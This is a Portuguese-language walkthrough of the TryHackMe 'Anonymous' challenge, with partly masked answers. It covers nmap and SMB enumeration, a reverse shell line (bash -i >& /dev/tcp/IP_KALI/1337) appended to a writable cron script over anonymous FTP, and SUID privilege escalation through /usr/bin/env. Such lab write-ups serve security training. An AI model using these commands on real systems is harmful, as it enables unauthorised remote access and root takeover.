# Anonymous

Sala: [Anonymous](https://tryhackme.com/room/anonymous) · Categoria: Challenge

## Pergunta 1 - Q1, número de portas

Inicie a Lab Machine e use a Kali pela VPN. Execute `nmap -sC -sV -p- IP` e conte somente as portas marcadas `open`, sem incluir estados filtrados.

Resposta: `...`

## Pergunta 2 - Q2, primeiro serviço

No mesmo resultado do Nmap, leia o nome do serviço da porta 21. Confira-o pela conexão anônima antes de usar seus arquivos na exploração.

Resposta: `f...`

## Pergunta 3 - Q3, segundo serviço

Ainda no Nmap, identifique o serviço das portas 139/445. Confirme que ele lista compartilhamentos com `smbclient -NL //IP`.

Resposta: `s...`

## Pergunta 4 - Q4, compartilhamento

Leia os nomes devolvidos por `smbclient -NL //IP` e anote o compartilhamento de imagens. Examine-o com `smbclient -N //IP/<NOME>` para confirmar que escolheu a entrada correta.

Resposta: `p...`

## Pergunta 5 - Q5, flag do usuário

Entre no FTP como `anonymous`. A pasta `scripts` contém `clean.sh`, uma nota e um log. Baixe-os, confira que o script aceita escrita e é executado periodicamente. Acrescente uma linha de shell reverso apontando para a Kali, por exemplo `bash -i >& /dev/tcp/IP_KALI/1337 0>&1`. Abra `nc -nlvp 1337`, envie o script por FTP com `put clean.sh` e aguarde a execução. Na shell recebida, leia `/home/namelessone/user.txt`.

Resposta: `90d...`

## Pergunta 6 - Q6, flag de root

Enumere SUID com `find / -perm -4000 2>/dev/null`. O binário `/usr/bin/env` permite iniciar `/bin/sh -p` com privilégios elevados. Confirme com `id`, leia `/root/root.txt` e encerre a Lab Machine.

Resposta: `4d9...`

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
